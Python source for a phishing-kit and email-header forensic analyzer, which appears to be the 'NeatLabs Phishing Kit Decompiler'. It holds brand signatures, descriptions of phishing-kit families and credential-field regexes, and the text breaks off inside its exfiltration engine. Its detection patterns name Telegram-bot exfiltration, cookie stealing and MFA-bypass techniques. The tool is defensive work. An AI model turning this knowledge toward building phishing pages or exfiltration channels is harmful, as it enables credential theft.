#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════╗
║          NEATLABS™  PHISHING  KIT  DECOMPILER   v2.5                ║
║     Dual-Mode Forensic Analysis: Phishing Pages + Email Headers     ║
║                                                                     ║
║   MODE 1 — PHISHING PAGE ANALYSIS (HTML/PHP):                       ║
║     • Credential fields harvested (passwords, SSN, CC, MFA, etc.)   ║
║     • Exfiltration endpoints (form actions, JS beacons, Telegram)   ║
║     • Brand being spoofed (Microsoft, Google, PayPal, etc.)         ║
║     • Evasion techniques (UA filtering, geofencing, bot detection)  ║
║     • Obfuscation methods (base64, char-code, hex encoding)         ║
║     • Known phishing kit family matching                            ║
║     • Full IOC extraction (URLs, domains, IPs, emails, hashes)      ║
║     • Risk scoring with severity-weighted analysis                  ║
║                                                                     ║
║   MODE 2 — EMAIL HEADER ANALYSIS (raw headers / .eml / .msg):      ║
║     • SPF / DKIM / DMARC authentication validation                  ║
║     • Sender spoofing detection (From/Return-Path/Reply-To)         ║
║     • Received chain hop tracing & relay analysis                   ║
║     • Payload URL extraction & brand cross-reference                ║
║     • Social engineering language detection                         ║
║     • X-header anomaly scanning                                     ║
║     • Full IOC extraction from headers + body                       ║
║                                                                     ║
║   Modes: GUI (tkinter) · CLI · JSON export · HTML report            ║
║                                                                     ║
║   © 2025 NeatLabs™ — Service-Disabled Veteran-Owned Small Business  ║
║   Stealth Entry LLC  ·  https://neatlabs.ai                         ║
╚══════════════════════════════════════════════════════════════════════╝

Usage:
    GUI Mode:    python phishing_decompiler.py
    CLI Mode:    python phishing_decompiler.py --cli -f page.html
    Email Mode:  python phishing_decompiler.py --cli -f headers.eml
    HTML Report: python phishing_decompiler.py --cli -f page.html --html -o report.html
    JSON Export: python phishing_decompiler.py --cli -f page.html --json -o report.json
    Demo Phish:  python phishing_decompiler.py --cli --demo
    Demo Email:  python phishing_decompiler.py --cli --demo-email
"""

__version__ = "2.5.0"
__author__  = "NeatLabs™"
__license__ = "MIT"

import re, os, sys, json, math, base64, hashlib, argparse, string, textwrap
import binascii, urllib.parse, webbrowser, threading, traceback
from datetime import datetime
from pathlib import Path
from html.parser import HTMLParser
from collections import Counter, defaultdict
from dataclasses import dataclass, field
from typing import List, Optional, Dict, Tuple, Set
from enum import Enum
from io import StringIO


# ═══════════════════════════════════════════════════════════════════════
# SECTION 1 — DATA MODELS & CONSTANTS
# ═══════════════════════════════════════════════════════════════════════

class Severity(Enum):
    CRITICAL = "CRITICAL"
    HIGH     = "HIGH"
    MEDIUM   = "MEDIUM"
    LOW      = "LOW"
    INFO     = "INFO"

SEVERITY_WEIGHT = {
    Severity.CRITICAL: 25, Severity.HIGH: 15,
    Severity.MEDIUM: 8,    Severity.LOW: 3,  Severity.INFO: 1,
}

SEVERITY_COLOR = {
    Severity.CRITICAL: "#DA3633", Severity.HIGH: "#F47067",
    Severity.MEDIUM: "#F0B429",   Severity.LOW: "#6CB4EE",
    Severity.INFO: "#768390",
}

@dataclass
class Finding:
    engine: str
    category: str
    title: str
    description: str
    severity: Severity
    evidence: str = ""
    mitre_id: str = ""

    def to_dict(self):
        return {
            "engine": self.engine, "category": self.category,
            "title": self.title, "description": self.description,
            "severity": self.severity.value, "evidence": self.evidence,
            "mitre_id": self.mitre_id,
        }

@dataclass
class BrandMatch:
    brand: str
    confidence: float
    indicators: List[str] = field(default_factory=list)

    def to_dict(self):
        return {"brand": self.brand, "confidence": self.confidence, "indicators": self.indicators}

@dataclass
class KitMatch:
    family: str
    confidence: float
    description: str = ""
    indicators: List[str] = field(default_factory=list)

    def to_dict(self):
        return {"family": self.family, "confidence": self.confidence,
                "description": self.description, "indicators": self.indicators}

@dataclass
class IOC:
    ioc_type: str  # url, domain, ip, email, hash, telegram_bot, api_endpoint
    value: str
    context: str = ""

    def to_dict(self):
        return {"type": self.ioc_type, "value": self.value, "context": self.context}

@dataclass
class DecompilerReport:
    filename: str = ""
    file_size: int = 0
    file_hash_md5: str = ""
    file_hash_sha256: str = ""
    generated_at: str = ""
    analysis_duration_ms: int = 0
    analysis_mode: str = "phishing_page"  # "phishing_page" or "email_header"
    risk_score: float = 0.0
    risk_level: str = "UNKNOWN"
    findings: List[Finding] = field(default_factory=list)
    brand_matches: List[BrandMatch] = field(default_factory=list)
    kit_matches: List[KitMatch] = field(default_factory=list)
    iocs: List[IOC] = field(default_factory=list)
    credential_types: List[str] = field(default_factory=list)
    exfil_endpoints: List[str] = field(default_factory=list)
    evasion_techniques: List[str] = field(default_factory=list)
    obfuscation_methods: List[str] = field(default_factory=list)
    decoded_strings: List[str] = field(default_factory=list)
    raw_html: str = ""
    deobfuscated_content: str = ""
    structure_summary: Dict = field(default_factory=dict)
    # Email-specific fields
    email_headers: Dict = field(default_factory=dict)       # parsed header key-value pairs
    email_auth: Dict = field(default_factory=dict)           # SPF/DKIM/DMARC results
    email_hops: List[Dict] = field(default_factory=list)     # received chain parsed hops
    email_sender_analysis: Dict = field(default_factory=dict) # from/return-path/reply-to analysis
    email_urls: List[str] = field(default_factory=list)      # URLs extracted from body

    def to_dict(self):
        d = {
            "meta": {
                "tool": f"NeatLabs Phishing Kit Decompiler v{__version__}",
                "filename": self.filename, "file_size": self.file_size,
                "md5": self.file_hash_md5, "sha256": self.file_hash_sha256,
                "generated_at": self.generated_at,
                "analysis_duration_ms": self.analysis_duration_ms,
                "analysis_mode": self.analysis_mode,
            },
            "risk": {"score": self.risk_score, "level": self.risk_level},
            "summary": {
                "credential_types": self.credential_types,
                "exfil_endpoints": self.exfil_endpoints,
                "evasion_techniques": self.evasion_techniques,
                "obfuscation_methods": self.obfuscation_methods,
            },
            "brands": [b.to_dict() for b in self.brand_matches],
            "kit_families": [k.to_dict() for k in self.kit_matches],
            "findings": [f.to_dict() for f in self.findings],
            "iocs": [i.to_dict() for i in self.iocs],
            "decoded_strings": self.decoded_strings[:50],
            "structure": self.structure_summary,
        }
        if self.analysis_mode == "email_header":
            d["email"] = {
                "headers": self.email_headers,
                "authentication": self.email_auth,
                "hops": self.email_hops,
                "sender_analysis": self.email_sender_analysis,
                "body_urls": self.email_urls,
            }
        return d


# ═══════════════════════════════════════════════════════════════════════
# SECTION 2 — BRAND SIGNATURES DATABASE
# ═══════════════════════════════════════════════════════════════════════

BRAND_SIGNATURES = {
    "Microsoft": {
        "domains": ["microsoft.com", "office.com", "live.com", "outlook.com",
                     "microsoftonline.com", "azure.com", "office365.com", "sharepoint.com",
                     "onedrive.com", "teams.microsoft.com", "login.microsoftonline.com"],
        "keywords": ["microsoft", "office 365", "office365", "outlook", "onedrive",
                      "sharepoint", "teams", "azure", "xbox", "windows", "hotmail",
                      "sign in to your account", "microsoft account", "stay signed in"],
        "image_patterns": [r"microsoft[-_]?logo", r"ms[-_]?logo", r"office[-_]?365",
                           r"favicon.*microsoft", r"windows[-_]?logo"],
        "css_hints": ["#0078d4", "#00a4ef", "segoe ui", "segoeui"],
    },
    "Google": {
        "domains": ["google.com", "gmail.com", "googleapis.com", "gstatic.com",
                     "accounts.google.com", "drive.google.com", "youtube.com"],
        "keywords": ["google", "gmail", "g suite", "google workspace", "google drive",
                      "sign in with google", "one account. all of google",
                      "use your google account", "youtube"],
        "image_patterns": [r"google[-_]?logo", r"gmail[-_]?logo", r"g[-_]?suite"],
        "css_hints": ["#4285f4", "#ea4335", "#fbbc05", "#34a853", "roboto", "product sans"],
    },
    "PayPal": {
        "domains": ["paypal.com", "paypalobjects.com", "symantec.com"],
        "keywords": ["paypal", "pay pal", "paypal.com", "resolution center",
                      "confirm your identity", "verify your account", "paypal account"],
        "image_patterns": [r"paypal[-_]?logo", r"pp[-_]?logo"],
        "css_hints": ["#003087", "#009cde", "#012169"],
    },
    "Apple": {
        "domains": ["apple.com", "icloud.com", "appleid.apple.com", "itunes.com"],
        "keywords": ["apple id", "icloud", "apple account", "app store", "itunes",
                      "apple inc", "find my", "manage your apple id"],
        "image_patterns": [r"apple[-_]?logo", r"apple[-_]?id"],
        "css_hints": ["#333333", "#0071e3", "sf pro", "san francisco", "-apple-system"],
    },
    "Amazon": {
        "domains": ["amazon.com", "amazon.co.uk", "amazonaws.com", "amazon.de",
                     "amazon.fr", "amazon.co.jp", "amazon.in"],
        "keywords": ["amazon", "prime", "your amazon account", "amazon.com",
                      "sign-in", "amazon prime", "kindle"],
        "image_patterns": [r"amazon[-_]?logo", r"prime[-_]?logo"],
        "css_hints": ["#ff9900", "#232f3e", "#febd69", "amazon ember"],
    },
    "Netflix": {
        "domains": ["netflix.com", "nflxext.com", "nflximg.net", "nflxso.net"],
        "keywords": ["netflix", "update your payment", "netflix account", "billing",
                      "membership", "streaming"],
        "image_patterns": [r"netflix[-_]?logo", r"nfx[-_]?logo"],
        "css_hints": ["#e50914", "#141414", "#b81d24", "netflix sans"],
    },
    "Chase Bank": {
        "domains": ["chase.com", "jpmorganchase.com", "jpmorgan.com"],
        "keywords": ["chase", "jpmorgan", "chase bank", "chase.com", "chase online",
                      "verify your identity", "account alert"],
        "image_patterns": [r"chase[-_]?logo", r"jpmorgan"],
        "css_hints": ["#117aca", "#0d5b95", "#1a6dab"],
    },
    "Bank of America": {
        "domains": ["bankofamerica.com", "bofa.com", "bac.com", "mbna.com"],
        "keywords": ["bank of america", "bofa", "merrill", "edd card",
                      "verify your identity", "online banking"],
        "image_patterns": [r"bofa[-_]?logo", r"bank.*america.*logo"],
        "css_hints": ["#012169", "#e31837", "#dc1431"],
    },
    "Wells Fargo": {
        "domains": ["wellsfargo.com", "wf.com"],
        "keywords": ["wells fargo", "wellsfargo", "wells fargo online"],
        "image_patterns": [r"wells[-_]?fargo", r"wf[-_]?logo"],
        "css_hints": ["#d71e28", "#ffcd41", "#bb0826"],
    },
    "Facebook": {
        "domains": ["facebook.com", "fb.com", "fbcdn.net", "fbsbx.com", "meta.com"],
        "keywords": ["facebook", "log into facebook", "connect with friends",
                      "create new account", "meta", "instagram", "fb.com"],
        "image_patterns": [r"facebook[-_]?logo", r"fb[-_]?logo", r"meta[-_]?logo"],
        "css_hints": ["#1877f2", "#4267b2", "#385898", "helvetica"],
    },
    "Instagram": {
        "domains": ["instagram.com", "cdninstagram.com", "ig.me"],
        "keywords": ["instagram", "log in to instagram", "insta"],
        "image_patterns": [r"instagram[-_]?logo", r"insta[-_]?logo"],
        "css_hints": ["#e4405f", "#c13584", "#833ab4"],
    },
    "LinkedIn": {
        "domains": ["linkedin.com", "licdn.com"],
        "keywords": ["linkedin", "sign in to linkedin", "professional network"],
        "image_patterns": [r"linkedin[-_]?logo", r"li[-_]?logo"],
        "css_hints": ["#0a66c2", "#004182", "#0077b5"],
    },
    "DHL": {
        "domains": ["dhl.com", "dhl.de", "dpdhl.com"],
        "keywords": ["dhl", "shipment", "tracking", "delivery notification",
                      "package delivery", "dhl express"],
        "image_patterns": [r"dhl[-_]?logo"],
        "css_hints": ["#d40511", "#ffcc00", "#ba0c2f"],
    },
    "USPS": {
        "domains": ["usps.com", "usps.gov"],
        "keywords": ["usps", "postal service", "tracking number", "redelivery",
                      "informed delivery"],
        "image_patterns": [r"usps[-_]?logo", r"postal.*logo"],
        "css_hints": ["#333366", "#004b87"],
    },
    "FedEx": {
        "domains": ["fedex.com"],
        "keywords": ["fedex", "fed ex", "federal express", "tracking", "shipment"],
        "image_patterns": [r"fedex[-_]?logo"],
        "css_hints": ["#4d148c", "#ff6200"],
    },
    "Dropbox": {
        "domains": ["dropbox.com", "dropboxstatic.com"],
        "keywords": ["dropbox", "shared a file", "view document", "dropbox paper"],
        "image_patterns": [r"dropbox[-_]?logo"],
        "css_hints": ["#0061ff", "#b4d0e7"],
    },
    "DocuSign": {
        "domains": ["docusign.com", "docusign.net"],
        "keywords": ["docusign", "please review and sign", "document to sign",
                      "electronic signature"],
        "image_patterns": [r"docusign[-_]?logo"],
        "css_hints": ["#ff5722", "#2a2d6f"],
    },
    "Coinbase": {
        "domains": ["coinbase.com", "cb.com"],
        "keywords": ["coinbase", "crypto", "bitcoin", "wallet", "verify identity"],
        "image_patterns": [r"coinbase[-_]?logo"],
        "css_hints": ["#0052ff", "#1652f0"],
    },
    "WhatsApp": {
        "domains": ["whatsapp.com", "wa.me"],
        "keywords": ["whatsapp", "verify your phone", "whatsapp web"],
        "image_patterns": [r"whatsapp[-_]?logo", r"wa[-_]?logo"],
        "css_hints": ["#25d366", "#128c7e", "#075e54"],
    },
    "IRS": {
        "domains": ["irs.gov"],
        "keywords": ["irs", "internal revenue", "tax refund", "tax return",
                      "w-2", "1099", "stimulus"],
        "image_patterns": [r"irs[-_]?logo", r"treasury"],
        "css_hints": ["#003366", "#006633"],
    },
}


# ═══════════════════════════════════════════════════════════════════════
# SECTION 3 — KNOWN KIT FAMILY SIGNATURES
# ═══════════════════════════════════════════════════════════════════════

KIT_FAMILY_SIGNATURES = [
    {
        "family": "16Shop",
        "description": "Commercial phishing-as-a-service kit targeting Apple, Amazon, PayPal, and Amex; sold on underground forums with license keys",
        "indicators": [
            r"16shop", r"antibot\.pw", r"\.ga/api", r"session_start\(\)",
            r"get_browser_fingerprint", r"file_get_contents.*api.*key",
            r"header\(.*Location.*result\)", r"licensedby16shop",
        ],
    },
    {
        "family": "Kr3pto",
        "description": "Advanced banking phishing kit targeting UK financial institutions; uses sophisticated anti-detection and OTP capture",
        "indicators": [
            r"kr3pto", r"kr3pto\.me", r"getClientIP", r"otp[-_]?capture",
            r"sms[-_]?interceptor", r"bank[-_]?otp", r"waiting[-_]?page",
            r"pin[-_]?entry", r"memorable[-_]?word",
        ],
    },
    {
        "family": "Chase XBALTI",
        "description": "Prolific Chase Bank phishing kit with animated loading screens and multi-step credential harvesting",
        "indicators": [
            r"xbalti", r"chaselogin", r"chase[-_]?verify",
            r"step[-_]?1.*step[-_]?2.*step[-_]?3", r"loading[-_]?animation",
            r"bankvalidation",
        ],
    },
    {
        "family": "Ex-Robotos",
        "description": "Email credential phishing kit with extensive bot detection, fingerprinting, and multi-layer obfuscation",
        "indicators": [
            r"ex[-_]?robotos", r"robotos", r"check[-_]?bot",
            r"navigator\.webdriver", r"phantomjs", r"puppeteer",
            r"headless.*chrome", r"selenium",
        ],
    },
    {
        "family": "LogoKit",
        "description": "Dynamic phishing kit that fetches brand logos at runtime via Clearbit/Google favicon APIs to spoof any brand",
        "indicators": [
            r"logo\.clearbit\.com", r"google\.com/s2/favicons",
            r"autocomplete.*logo", r"fetch.*favicon",
            r"dynamiclogo", r"brandkit",
        ],
    },
    {
        "family": "Storm-1575 / DadSec / Phoenix",
        "description": "Adversary-in-the-middle (AiTM) phishing kit that proxies real login pages to capture session cookies and bypass MFA",
        "indicators": [
            r"aitm", r"transparent[-_]?proxy", r"session[-_]?cookie[-_]?capture",
            r"proxy[-_]?pass", r"real[-_]?time[-_]?relay", r"dadsec",
            r"phoenix[-_]?panel", r"reverse[-_]?proxy.*login",
        ],
    },
    {
        "family": "Greatness PaaS",
        "description": "Phishing-as-a-Service platform targeting Microsoft 365 with MFA bypass; Telegram-based exfiltration",
        "indicators": [
            r"greatness", r"grt[-_]?panel", r"mfa[-_]?bypass",
            r"telegram.*bot.*token", r"session[-_]?token[-_]?grab",
            r"api\.telegram\.org.*sendMessage",
        ],
    },
    {
        "family": "EvilProxy",
        "description": "Reverse proxy phishing service that steals session cookies to bypass any MFA; targets enterprise SSO portals",
        "indicators": [
            r"evilproxy", r"evil[-_]?proxy", r"moloch",
            r"cookie[-_]?steal", r"session[-_]?replay",
            r"sso[-_]?intercept",
        ],
    },
    {
        "family": "V3B / Caffeine",
        "description": "BEC/phishing platform with email templates, anti-detection modules, and Telegram C2 integration",
        "indicators": [
            r"v3b[-_]?panel", r"caffeine[-_]?phish", r"bec[-_]?tool",
            r"email[-_]?template.*corporate", r"ceo[-_]?fraud",
        ],
    },
    {
        "family": "Telegram Exfil Kit",
        "description": "Generic phishing kit family using Telegram Bot API for real-time credential exfiltration and victim notification",
        "indicators": [
            r"api\.telegram\.org/bot", r"chat_id.*sendMessage",
            r"telegram[-_]?bot", r"tg[-_]?notify", r"bot\d+:AA",
            r"sendDocument.*telegram",
        ],
    },
    {
        "family": "Modlishka",
        "description": "Open-source reverse proxy tool repurposed for phishing; intercepts credentials and 2FA tokens in real time",
        "indicators": [
            r"modlishka", r"phishingDomain", r"terminateTriggers",
            r"trackingParam", r"credParams",
        ],
    },
    {
        "family": "Gophish Derivative",
        "description": "Modified GoPhish framework deployments used for malicious phishing campaigns",
        "indicators": [
            r"gophish", r"rid=\w+", r"tracking.*pixel.*rid",
            r"/track\?", r"campaign_id",
        ],
    },
    {
        "family": "Scattered Spider / 0ktapus",
        "description": "Phishing kit associated with Scattered Spider threat group targeting Okta SSO portals with domain-typosquatting",
        "indicators": [
            r"okta.*login", r"0ktapus", r"sso[-_]?phish",
            r"workforce[-_]?identity", r"oktapreview",
        ],
    },
    {
        "family": "Tycoon 2FA",
        "description": "AiTM phishing kit using WebSocket-based real-time session hijacking to bypass two-factor authentication",
        "indicators": [
            r"tycoon", r"tycoon[-_]?2fa", r"websocket.*proxy",
            r"ws://.*relay", r"wss://.*live",
        ],
    },
]


# ═══════════════════════════════════════════════════════════════════════
# SECTION 4 — CREDENTIAL FIELD PATTERNS
# ═══════════════════════════════════════════════════════════════════════

CREDENTIAL_PATTERNS = {
    "Password": {
        "input_names": [r"pass(?:word|wd|w)?", r"pwd", r"secret", r"pin", r"passcode",
                        r"user[-_]?pass", r"loginpassword", r"passwd"],
        "input_types": ["password"],
        "severity": Severity.CRITICAL,
    },
    "Email Address": {
        "input_names": [r"e?-?mail", r"user(?:name|id|login)?", r"login",
                        r"account", r"signin[-_]?email", r"emailAddress"],
        "input_types": ["email"],
        "severity": Severity.HIGH,
    },
    "Credit Card Number": {
        "input_names": [r"card[-_]?num", r"cc[-_]?num", r"credit[-_]?card", r"pan",
                        r"card[-_]?number", r"cardno", r"acct[-_]?num"],
        "input_types": [],
        "placeholders": [r"\d{4}[\s-]?\d{4}", r"card number", r"xxxx"],
        "severity": Severity.CRITICAL,
    },
    "CVV / Security Code": {
        "input_names": [r"cvv", r"cvc", r"cv2", r"cvn", r"security[-_]?code",
                        r"card[-_]?code", r"verification[-_]?code"],
        "input_types": [],
        "severity": Severity.CRITICAL,
    },
    "Card Expiry": {
        "input_names": [r"exp", r"expir", r"mm[-_/]?yy", r"expdate",
                        r"card[-_]?expiry", r"valid[-_]?thru"],
        "input_types": ["month"],
        "severity": Severity.CRITICAL,
    },
    "Social Security Number": {
        "input_names": [r"ssn", r"social[-_]?security", r"ss[-_]?num",
                        r"tax[-_]?id", r"tin", r"national[-_]?id"],
        "input_types": [],
        "placeholders": [r"\d{3}[-]?\d{2}[-]?\d{4}", r"xxx-xx-xxxx"],
        "severity": Severity.CRITICAL,
    },
    "Date of Birth": {
        "input_names": [r"dob", r"date[-_]?of[-_]?birth", r"birth[-_]?date",
                        r"birthday", r"bday"],
        "input_types": ["date"],
        "severity": Severity.HIGH,
    },
    "Phone Number": {
        "input_names": [r"phone", r"mobile", r"cell", r"tel(?:ephone)?",
                        r"sms", r"contact[-_]?number"],
        "input_types": ["tel"],
        "severity": Severity.HIGH,
    },
    "MFA / OTP Code": {
        "input_names": [r"otp", r"mfa", r"2fa", r"totp", r"one[-_]?time",
                        r"verification[-_]?code", r"sms[-_]?code", r"auth[-_]?code",
                        r"token", r"security[-_]?key"],
        "input_types": [],
        "severity": Severity.CRITICAL,
    },
    "Bank Account / Routing": {
        "input_names": [r"account[-_]?num", r"routing", r"aba", r"swift",
                        r"iban", r"bsb", r"sort[-_]?code", r"bank[-_]?account"],
        "input_types": [],
        "severity": Severity.CRITICAL,
    },
    "Full Name": {
        "input_names": [r"full[-_]?name", r"first[-_]?name", r"last[-_]?name",
                        r"fname", r"lname", r"surname", r"billing[-_]?name"],
        "input_types": [],
        "severity": Severity.MEDIUM,
    },
    "Address": {
        "input_names": [r"address", r"street", r"city", r"state", r"zip",
                        r"postal", r"country", r"billing[-_]?addr"],
        "input_types": [],
        "severity": Severity.MEDIUM,
    },
    "Memorable Word / Security Question": {
        "input_names": [r"memorable", r"security[-_]?question", r"security[-_]?answer",
                        r"mother.*maiden", r"first[-_]?pet", r"secret[-_]?question"],
        "input_types": [],
        "severity": Severity.HIGH,
    },
    "Driver License": {
        "input_names": [r"driver", r"license[-_]?num", r"dl[-_]?num", r"id[-_]?number"],
        "input_types": [],
        "severity": Severity.CRITICAL,
    },
    "Cryptocurrency Wallet": {
        "input_names": [r"wallet", r"seed[-_]?phrase", r"private[-_]?key",
                        r"recovery[-_]?phrase", r"mnemonic", r"passphrase"],
        "input_types": [],
        "severity": Severity.CRITICAL,
    },
}


# ═══════════════════════════════════════════════════════════════════════
# SECTION 5 — HTML STRUCTURE PARSER
# ═══════════════════════════════════════════════════════════════════════

class PhishingHTMLParser(HTMLParser):
    """Extract structured data from HTML for downstream analysis."""

    def __init__(self):
        super().__init__()
        self.forms = []       # [{action, method, inputs:[{name,type,placeholder,value}]}]
        self.scripts = []     # list of inline JS content
        self.script_srcs = [] # external script URLs
        self.links = []       # stylesheet + link hrefs
        self.images = []      # img src
        self.metas = []       # meta tags as dicts
        self.titles = []
        self.hidden_inputs = []
        self.iframes = []
        self.anchors = []     # href values
        self.styles = []      # inline <style> content
        self.all_text = []

        self._in_form = False
        self._current_form = None
        self._in_script = False
        self._script_buf = ""
        self._in_title = False
        self._title_buf = ""
        self._in_style = False
        self._style_buf = ""
        self._in_noscript = False

    def handle_starttag(self, tag, attrs):
        d = dict(attrs)
        tl = tag.lower()

        if tl == "form":
            self._in_form = True
            self._current_form = {
                "action": d.get("action", ""),
                "method": (d.get("method", "GET")).upper(),
                "inputs": [],
                "enctype": d.get("enctype", ""),
                "id": d.get("id", ""),
                "class": d.get("class", ""),
            }
        elif tl == "input" and self._in_form and self._current_form:
            inp = {
                "name": d.get("name", ""),
                "type": d.get("type", "text").lower(),
                "placeholder": d.get("placeholder", ""),
                "value": d.get("value", ""),
                "id": d.get("id", ""),
                "class": d.get("class", ""),
                "autocomplete": d.get("autocomplete", ""),
                "maxlength": d.get("maxlength", ""),
                "pattern": d.get("pattern", ""),
            }
            self._current_form["inputs"].append(inp)
            if inp["type"] == "hidden":
                self.hidden_inputs.append(inp)
        elif tl == "input" and not self._in_form:
            inp = {
                "name": d.get("name", ""),
                "type": d.get("type", "text").lower(),
                "placeholder": d.get("placeholder", ""),
                "value": d.get("value", ""),
                "id": d.get("id", ""),
            }
            if inp["type"] == "hidden":
                self.hidden_inputs.append(inp)
        elif tl == "textarea" and self._in_form and self._current_form:
            self._current_form["inputs"].append({
                "name": d.get("name", ""), "type": "textarea",
                "placeholder": d.get("placeholder", ""), "value": "",
                "id": d.get("id", ""),
            })
        elif tl == "select" and self._in_form and self._current_form:
            self._current_form["inputs"].append({
                "name": d.get("name", ""), "type": "select",
                "placeholder": "", "value": "",
                "id": d.get("id", ""),
            })
        elif tl == "script":
            src = d.get("src", "")
            if src:
                self.script_srcs.append(src)
            self._in_script = True
            self._script_buf = ""
        elif tl == "link":
            self.links.append(d)
        elif tl == "img":
            self.images.append(d.get("src", ""))
        elif tl == "meta":
            self.metas.append(d)
        elif tl == "title":
            self._in_title = True
            self._title_buf = ""
        elif tl == "style":
            self._in_style = True
            self._style_buf = ""
        elif tl == "iframe":
            self.iframes.append(d)
        elif tl == "a":
            href = d.get("href", "")
            if href:
                self.anchors.append(href)
        elif tl == "noscript":
            self._in_noscript = True

    def handle_endtag(self, tag):
        tl = tag.lower()
        if tl == "form" and self._in_form:
            self._in_form = False
            if self._current_form:
                self.forms.append(self._current_form)
            self._current_form = None
        elif tl == "script":
            self._in_script = False
            if self._script_buf.strip():
                self.scripts.append(self._script_buf)
            self._script_buf = ""
        elif tl == "title":
            self._in_title = False
            if self._title_buf.strip():
                self.titles.append(self._title_buf.strip())
        elif tl == "style":
            self._in_style = False
            if self._style_buf.strip():
                self.styles.append(self._style_buf)
        elif tl == "noscript":
            self._in_noscript = False

    def handle_data(self, data):
        if self._in_script:
            self._script_buf += data
        elif self._in_title:
            self._title_buf += data
        elif self._in_style:
            self._style_buf += data
        else:
            stripped = data.strip()
            if stripped and not self._in_noscript:
                self.all_text.append(stripped)

    def handle_comment(self, data):
        pass  # could scan comments for kit signatures if desired


# ═══════════════════════════════════════════════════════════════════════
# SECTION 6 — ENGINE 1: CREDENTIAL HARVESTING ANALYZER
# ═══════════════════════════════════════════════════════════════════════

class CredentialHarvestingEngine:
    """Identifies what credentials a phishing page attempts to collect."""

    ENGINE_NAME = "Credential Harvesting"

    def analyze(self, parsed: PhishingHTMLParser, raw: str, report: DecompilerReport):
        cred_set = set()

        # Check form inputs
        for form in parsed.forms:
            for inp in form["inputs"]:
                if inp["type"] == "submit":
                    continue
                self._check_input(inp, cred_set, report, form)

        # Check orphan inputs (outside forms — JS-driven exfil)
        all_names_in_forms = set()
        for form in parsed.forms:
            for inp in form["inputs"]:
                all_names_in_forms.add(inp.get("name", ""))

        # Regex scan the raw HTML for input fields the parser might miss
        for m in re.finditer(r'<input[^>]*>', raw, re.I):
            tag_str = m.group(0)
            name_m = re.search(r'name=["\']?([^"\'>\s]+)', tag_str, re.I)
            type_m = re.search(r'type=["\']?([^"\'>\s]+)', tag_str, re.I)
            ph_m = re.search(r'placeholder=["\']([^"\']*)', tag_str, re.I)
            if name_m:
                inp = {
                    "name": name_m.group(1),
                    "type": type_m.group(1).lower() if type_m else "text",
                    "placeholder": ph_m.group(1) if ph_m else "",
                    "value": "", "id": "",
                }
                if inp["name"] not in all_names_in_forms:
                    self._check_input(inp, cred_set, report, None)

        # Check for password-type inputs
        password_inputs = re.findall(r'type=["\']password["\']', raw, re.I)
        if password_inputs and "Password" not in cred_set:
            cred_set.add("Password")
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Credential Harvesting",
                title="Password Input Field Detected",
                description=f"Found {len(password_inputs)} password-type input field(s)",
                severity=Severity.CRITICAL,
                evidence="type='password'",
                mitre_id="T1056.003",
            ))

        # Check for multi-step flows (common in advanced kits)
        step_patterns = re.findall(r'step[-_]?\d|phase[-_]?\d|page[-_]?\d|stage[-_]?\d', raw, re.I)
        if len(step_patterns) >= 2:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Credential Harvesting",
                title="Multi-Step Credential Harvesting Flow",
                description=f"Detected {len(step_patterns)} step indicators — kit uses progressive disclosure to collect credentials across multiple pages",
                severity=Severity.HIGH,
                evidence=", ".join(step_patterns[:5]),
                mitre_id="T1056.003",
            ))

        report.credential_types = sorted(cred_set)

    def _check_input(self, inp, cred_set, report, form):
        name = (inp.get("name", "") + " " + inp.get("id", "")).lower()
        itype = inp.get("type", "text").lower()
        placeholder = inp.get("placeholder", "").lower()
        combined = f"{name} {itype} {placeholder}"

        for cred_type, patterns in CREDENTIAL_PATTERNS.items():
            matched = False
            match_evidence = ""

            # Check input names/ids
            for pat in patterns.get("input_names", []):
                if re.search(pat, combined, re.I):
                    matched = True
                    match_evidence = f"name/id matches: {pat}"
                    break

            # Check input types
            if not matched and itype in patterns.get("input_types", []):
                matched = True
                match_evidence = f"input type: {itype}"

            # Check placeholders
            if not matched:
                for pat in patterns.get("placeholders", []):
                    if re.search(pat, placeholder, re.I):
                        matched = True
                        match_evidence = f"placeholder matches: {pat}"
                        break

            if matched and cred_type not in cred_set:
                cred_set.add(cred_type)
                form_info = ""
                if form:
                    action = form.get("action", "N/A")
                    form_info = f" → submits to: {action}"
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Credential Harvesting",
                    title=f"Harvests {cred_type}",
                    description=f"Input field designed to capture {cred_type}{form_info}",
                    severity=patterns["severity"],
                    evidence=f"{match_evidence} | field='{inp.get('name', '')}' placeholder='{inp.get('placeholder', '')}'",
                    mitre_id="T1056.003",
                ))


# ═══════════════════════════════════════════════════════════════════════
# SECTION 7 — ENGINE 2: EXFILTRATION ENDPOINT ANALYZER
# ═══════════════════════════════════════════════════════════════════════

class ExfiltrationEngine:
    """Identifies where stolen data gets sent."""

    ENGINE_NAME = "Exfiltration Analysis"

    # Suspicious TLDs commonly used in phishing
    SUSPICIOUS_TLDS = {".tk", ".ml", ".ga", ".cf", ".gq", ".xyz", ".top", ".buzz",
                       ".club", ".icu", ".work", ".rest", ".fit", ".casa", ".cyou"}

    def analyze(self, parsed: PhishingHTMLParser, raw: str, report: DecompilerReport):
        endpoints = set()
        js_combined = "\n".join(parsed.scripts)

        # 1. Form actions
        for form in parsed.forms:
            action = form.get("action", "").strip()
            if action and action not in ("#", "", "javascript:void(0)"):
                endpoints.add(action)
                sev = Severity.CRITICAL if action.startswith("http") else Severity.HIGH
                if any(action.lower().endswith(tld) or f"{tld}/" in action.lower()
                       for tld in self.SUSPICIOUS_TLDS):
                    sev = Severity.CRITICAL
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Data Exfiltration",
                    title=f"Form Submits to External Endpoint",
                    description=f"Form action: {action} (method: {form.get('method', 'GET')})",
                    severity=sev,
                    evidence=f"<form action='{action}' method='{form.get('method', 'GET')}'>",
                    mitre_id="T1041",
                ))

        # 2. Telegram Bot API endpoints
        tg_patterns = [
            r'api\.telegram\.org/bot([A-Za-z0-9:_-]+)/([a-zA-Z]+)',
            r'telegram\.org/bot([^/"\']+)',
            r'bot(\d+:[A-Za-z0-9_-]+)',
            r'chat_id[=:]\s*["\']?(-?\d+)',
        ]
        for pat in tg_patterns:
            for m in re.finditer(pat, raw, re.I):
                ep = m.group(0)
                endpoints.add(ep)
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Data Exfiltration",
                    title="Telegram Bot Exfiltration Endpoint",
                    description=f"Credentials exfiltrated to Telegram bot: {ep}",
